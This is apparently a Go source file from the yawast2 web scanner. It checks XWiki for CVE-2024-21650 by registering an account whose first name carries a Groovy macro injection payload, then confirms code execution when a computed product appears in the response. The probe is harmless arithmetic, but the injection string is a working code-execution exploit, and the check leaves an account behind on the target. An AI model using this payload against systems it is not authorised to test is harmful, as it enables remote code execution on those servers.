package apps

import (
	"context"
	"fmt"
	"math/rand/v2"
	"net/http"
	"net/url"
	"regexp"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(XWikiRegister{}) }

const ruleXWikiRegister = "app.xwiki.cve-2024-21650"

var xwikiFormToken = regexp.MustCompile(`name="form_token" value="([^"]+)"`)

// XWikiRegister checks XWiki for CVE-2024-21650 (2.2 to 14.10.16, 15.0 to
// 15.5.2, 15.6 to 15.7): the self-registration page renders the new
// user's name in its success message as wiki syntax, so a name that ends
// the message's markup runs macros, Groovy among them ({{async}} lifts the
// page's rights check), for anyone who can register.
//
// It registers an account (yw<random>, a password of its own, an
// example.test address) whose first name prints a product of two random
// numbers in Groovy: the product in the success message is the finding.
// The account stays (XWiki has no self-service deletion), so it runs at
// --level intrusive. 15.5.3 shows the name as written.
type XWikiRegister struct{}

func (XWikiRegister) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.xwiki-register",
		Name: "XWiki registration Groovy injection (CVE-2024-21650)",
		Description: "On XWiki with self-registration, registers an account whose first name prints a computed product " +
			"in Groovy: the product in the success message means anyone runs code. The account stays.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Intrusive,
		Tags:          []string{"apps", "xwiki", "java", "rce", "injection"},
		Rules:         []string{ruleXWikiRegister},
	}
}

func (XWikiRegister) Run(ctx context.Context, env *engine.Env) error {
	base := xwikiBase(ctx, env)
	if base == "" {
		return nil
	}
	// The REST base is <context>/rest: the registration page is
	// <context>/bin/register/XWiki/XWikiRegister.
	ctxPath := strings.TrimSuffix(strings.TrimSuffix(base, "/"), "/rest")
	register := env.Target.ResolveReference(&url.URL{Path: ctxPath + "/bin/register/XWiki/XWikiRegister"}).String()
	page, err := env.HTTP.Get(ctx, register)
	if err != nil || page.Response.StatusCode != http.StatusOK || !strings.Contains(string(page.Body), `name="register_first_name"`) {
		return nil // no self-registration
	}
	m := xwikiFormToken.FindSubmatch(page.Body)
	if m == nil {
		return nil
	}
	var cookies []string
	for _, c := range page.Response.Cookies() {
		cookies = append(cookies, c.Name+"="+c.Value)
	}
	a, b := 1000+rand.IntN(9000), 1000+rand.IntN(9000) //nolint:gosec // not a secret
	product := strconv.Itoa(a * b)
	first := fmt.Sprintf("]]{{/html}}{{async}}{{groovy}}println(%d*%d){{/groovy}}{{/async}}", a, b)
	name := "yw" + strings.ToLower(inject.Letters(10))
	password := "Yw-" + inject.Letters(12) + "-9"
	form := url.Values{"parent": {"xwiki:Main.UserDirectory"}, "register_first_name": {first}, "register_last_name": {"Yawast"},
		"xwikiname": {name}, "register_password": {password}, "register2_password": {password},
		"register_email": {name + "@example.test"}, "form_token": {string(m[1])}, "xredirect": {""}}
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, register, strings.NewReader(form.Encode()))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	if len(cookies) > 0 {
		req.Header.Set("Cookie", strings.Join(cookies, "; "))
	}
	ex, err := env.HTTP.Do(req)
	if err != nil || !strings.Contains(string(ex.Body), product) || strings.Contains(string(ex.Body), fmt.Sprintf("%d*%d", a, b)) {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = "register_first_name=" + first
	ev.Highlight = product
	ev.Data = map[string]string{"account": name + " (left in place)",
		"shown": fmt.Sprintf("the registration's success message showed %s, the Groovy product of %d*%d in the first name, "+
			"not the name as written", product, a, b)}
	env.Emit(finding.Finding{RuleID: ruleXWikiRegister, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: register, Method: http.MethodPost, Parameter: "register_first_name", ParameterIn: "body-form"},
		Evidence: ev})
	return nil
}
